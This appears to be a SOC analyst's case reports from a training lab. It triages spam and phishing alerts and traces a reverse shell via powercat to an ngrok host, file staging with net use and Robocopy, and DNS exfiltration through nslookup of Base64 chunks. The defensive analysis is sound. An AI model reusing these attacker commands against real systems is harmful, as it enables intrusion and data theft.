# Case reports

## Spam emails (false positive)

**Alert 1000.** `eileen@trendymillineryco.me` → `support@tryhatme.com`, "Inheritance Alert" asking for banking details.
- No attachment, no URL. TryDetectThis: clean.
- SIEM shows earlier outbound mail from support@ to the same domain, so it is a known external contact.
- No reply with data and no endpoint activity linked to the domain.
- **Verdict:** false positive (spam). Recommend tuning the "unusual TLD" rule.

**Alert 1003.** `leonard@fashionindustrytrends.xyz` → `yani.zubair@tryhatme.com`, "Grow Your Hat Business Overnight".
- No attachment and no URL despite "just click". Single inbound event, no replies, no endpoint activity.
- **Verdict:** false positive (spam). Recommend blocking the sender domain.

## Phishing with attachment (true positive, escalated)

`john@hatmakereurope.xyz` → `michael.ascot@tryhatme.com`, "FINAL NOTICE: Overdue Payment - Account Suspension Imminent", attachment `ImportantInvoice-Febrary.zip`.
- Social engineering: urgency, legal threat, misspelled file name, `.zip` from a `.xyz` domain.
- Delivered to michael.ascot only.
- On win-3450: Outlook → Explorer opens the attachment → PowerShell downloads powercat in memory and opens a reverse shell to `2.tcp.ngrok.io:19282`.
- **Verdict:** true positive. **Escalated** to IR: the payload ran and led to data theft.

## Network share mapping, staging and DNS exfiltration (true positive, escalated)

On win-3450, `powershell.exe` PID 3728:
- `net use Z: \\FILESRV-01\SSF-FinancialRecords`
- `Robocopy . C:\Users\michael.ascot\downloads\exfiltration /E`
- `net use Z: /delete`
- many `nslookup <Base64 chunk>.haz4rdw4re.io` from the exfiltration folder; chunks begin with `UEsDB` (ZIP header).

**Impact:** financial records from FILESRV-01 were exfiltrated over DNS.
**Action:** escalate; isolate win-3450; reset the user's credentials; block haz4rdw4re.io, hatmakereurope.xyz and *.ngrok.io; purge the email; review FILESRV-01 access.

## Windows noise (false positive)

| Host | Process | Parent | Reason |
|---|---|---|---|
| win-3455 | `WUDFHost.exe` (driver framework host) | `services.exe` | Expected parent, System32 path, standard UMDF arguments |
| win-3451 | `taskhostw.exe KEYROAMING` | `svchost.exe` | Built-in scheduled task for credential key roaming |
| win-3459 | `sethc.exe /AccessibilitySoundAgent` | `AtBroker.exe` | Legitimate Sticky Keys sound agent; no shell spawned from sethc (no T1546.008 backdoor) |

The same parent PID (3531) on two different hosts is a coincidence: PIDs are only unique per host.
